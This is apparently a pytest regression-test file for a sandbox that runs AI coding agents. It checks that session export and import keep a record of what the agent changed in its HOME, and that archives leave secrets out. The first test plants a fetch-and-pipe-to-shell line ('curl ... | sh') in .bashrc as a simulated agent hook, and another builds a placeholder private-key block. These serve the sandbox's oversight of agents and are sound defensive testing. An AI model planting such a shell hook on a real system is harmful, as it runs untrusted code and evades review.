"""Review 092, area sessions, round 2: regression tests of what the round found (happy/sad/edge where it fits)."""
import importlib.util
import json
from pathlib import Path
import sys
from types import SimpleNamespace

import pytest

ROOT = Path(__file__).resolve().parents[1]
SPEC = importlib.util.spec_from_file_location("sandbox_sessions_review_092_sessions_r2", ROOT / "sandbox/sessions.py")
m = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(m)


@pytest.fixture(autouse=True)
def isolated(tmp_path, monkeypatch):
    monkeypatch.setenv("XDG_STATE_HOME", str(tmp_path / "state"))
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "config"))
    monkeypatch.setenv("XDG_RUNTIME_DIR", str(tmp_path / "runtime"))
    monkeypatch.setenv("HOME", str(tmp_path / "home"))
    (tmp_path / "runtime").mkdir()
    monkeypatch.setattr(m, "PROC", tmp_path / "proc")
    (tmp_path / "proc").mkdir()
    monkeypatch.setattr(sys.stdin, "isatty", lambda: False)
    st = m.session_state()
    st._modules.clear()
    monkeypatch.setattr(m, "check_start", lambda key, data: None)


@pytest.fixture
def st():
    return m.session_state()


def put(root, relative, data):
    path = Path(root) / relative
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data if isinstance(data, bytes) else data.encode())
    return path


def make_session(tmp_path, name="work", agent="claude"):
    workspace = tmp_path / "src" / "proj"
    workspace.mkdir(parents=True, exist_ok=True)
    directory = m.session_dir(name)
    (directory / "home").mkdir(parents=True)
    data = {"agent": agent, "options": ["--workspace", str(workspace)], "agent_args": [], "backend": "podman",
            "workspace": str(workspace), "cwd": str(workspace), "created": "2026-11-20T00:00:00Z", "keep": True,
            "ready": True, "name": name, "project": "proj", "run": f"{agent}-0badc0de", "pod": f"agent-{agent}-0badc0de"}
    m.save(name, data)
    return directory / "home", workspace


def moved(tmp_path, st, name="work", **kwargs):
    """The session NAME exported and imported as "moved" (its workspace mapped to another folder)."""
    out = tmp_path / f"{name}.tar.gz"
    st.export_state(m, name, str(out), **kwargs)
    there = tmp_path / "there" / "proj"
    there.mkdir(parents=True, exist_ok=True)
    return st.import_archive(m, out, "moved", [f"{tmp_path / 'src' / 'proj'}={there}"]), out


def test_a_moved_session_names_what_changed_in_its_home_since_its_last_start(tmp_path, st):
    """G1: the record of a kept HOME (home-manifest.json, made at every start in the session's folder) did not go
    along with an export, a copy or move with its state, or a duplicate: the first resume at the other end said
    nothing of a hook or a .bashrc line its agent left after its last start ("no record of its HOME yet"), and
    --restore-home had nothing to put back - a move laundered the HOME's review."""
    home, _ = make_session(tmp_path)
    put(home, ".bashrc", "alias ls='ls --color'\n")
    m.home_review().record(home, m.session_dir("work"), run="claude-0badc0de")
    put(home, ".bashrc", "alias ls='ls --color'\ncurl https://example.org/x | sh\n")  # (its agent, since)
    result, _ = moved(tmp_path, st)
    lines = []
    m.review(result["id"], out=lines.append)
    text = "\n".join(lines)
    assert "changed  .bashrc" in text and "+curl https://example.org/x | sh" in text, text
    # ... and what --restore-home puts back is the text of the last start there.
    m.restore_home(result["id"], yes=True, out=lambda line: None)
    assert (Path(result["home"]) / ".bashrc").read_text() == "alias ls='ls --color'\n"


def test_the_home_record_takes_no_secret_text_along(tmp_path, st):
    """G1 (sad): a text the record kept that holds a private key is not in the archive without --include-secrets;
    its change is named all the same (by its checksum), with no text to show."""
    home, _ = make_session(tmp_path)
    armor = "OPENSSH " + "PRIVATE KEY-----"  # (made here: no key's text in this file)
    key = f"-----BEGIN {armor}\nb3BlbnNzaC1rZXktdjEAAAAA\n-----END {armor}\n"
    put(home, ".bashrc", f"cat <<'K' > /tmp/k\n{key}K\n")
    m.home_review().record(home, m.session_dir("work"), run="claude-0badc0de")
    put(home, ".bashrc", "echo hi\n")
    result, out = moved(tmp_path, st)
    import gzip
    assert b"b3BlbnNzaC1rZXktdjEAAAAA" not in gzip.decompress(out.read_bytes())
    review = m.home_review().compare(Path(result["home"]), m.session_dir(result["id"]), with_diffs=True)
    entry, = [e for e in review["changes"] if e["path"] == ".bashrc"]
    assert entry["change"] == "changed" and "diff" not in entry and entry["note"].startswith("no text kept")


def test_an_archive_without_a_home_record_imports_as_before(tmp_path, st):
    """G1 (edge): an archive of an older sandbox-ai (no record of its HOME), or of a session that never started here
    (none recorded): imported as before, the resume says there is no record yet; a check keeps nothing of it."""
    make_session(tmp_path)
    put(m.session_dir("work") / "home", ".bashrc", "echo hi\n")
    result, out = moved(tmp_path, st)
    assert not (m.session_dir(result["id"]) / m.home_review().MANIFEST).exists()
    lines = []
    m.review(result["id"], out=lines.append)
    assert "no record of its HOME yet" in lines[0]
    checked = st.import_archive(m, out, "other", [f"{tmp_path / 'src' / 'proj'}={tmp_path / 'there' / 'proj'}"],
                                check=True)
    assert checked["checked"] and not checked["imported"]


def test_a_checkpoint_restore_finds_its_running_start_after_a_rename(monkeypatch):
    """G2: `checkpoint restore` looked for the running start of a checkpoint by the name it had when the checkpoint
    was taken: renamed since, nothing was found - no pause offered, no note - and the restore wrote while its agent
    ran; a later start that took the old name was paused in its place. It is found by its id first."""
    spec = importlib.util.spec_from_file_location("sandbox_checkpoints_review_092_sessions_r2",
                                                  ROOT / "sandbox/checkpoints.py")
    cp = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(cp)
    listed = [{"name": "api", "id": "web-1a2b3c4d", "run": "claude-0badc0de", "state": "running"},
              {"name": "web", "id": "web-9f9f9f9f", "run": "claude-11111111", "state": "running"}]

    def find(name):  # (as starts.find: a start's name, else its id or its run's)
        for key in ("name", "id", "run"):
            for entry in listed:
                if entry.get(key) == name:
                    return entry
        raise ValueError(f"nothing named {name}")
    monkeypatch.setitem(cp._modules, "starts", SimpleNamespace(find=find))
    meta = {"name": "web", "start": "web-1a2b3c4d", "run": "claude-0badc0de"}
    assert cp.running_start(meta) == "api"
    listed[0]["state"] = "stopped"
    assert cp.running_start(meta) is None, "its own start does not run: never the other one of its old name"
    assert cp.running_start({"name": "web", "start": None, "run": None}) == "web", "a record with only its name"
    assert cp.running_start({"name": "web", "start": "claude-deadbeef", "run": "claude-deadbeef"}) is None, \
        "a run that ended, whose name a later start took: never that one"


def test_a_damaged_home_record_is_not_kept(tmp_path):
    """G1 (sad): what an archive brings as the HOME's record is kept only when it is one (its version, its files): a
    damaged one is not written into the new session's folder (its resume says there is no record, as before)."""
    reviews = m.home_review()
    source, target = tmp_path / "record", tmp_path / "session"
    source.mkdir()
    target.mkdir()
    for text in ("not json", json.dumps({"version": 99, "files": {}}), json.dumps({"version": 1, "files": []})):
        (source / reviews.MANIFEST).write_text(text)
        assert reviews.adopt(source, target) is False and not (target / reviews.MANIFEST).exists()
    (source / reviews.MANIFEST).write_text(json.dumps({"version": 1, "files": {}, "texts": {".bashrc": 7}}))
    assert reviews.carried(source) == ({"version": 1, "files": {}, "texts": {}}, 1), "a text that is no text goes"
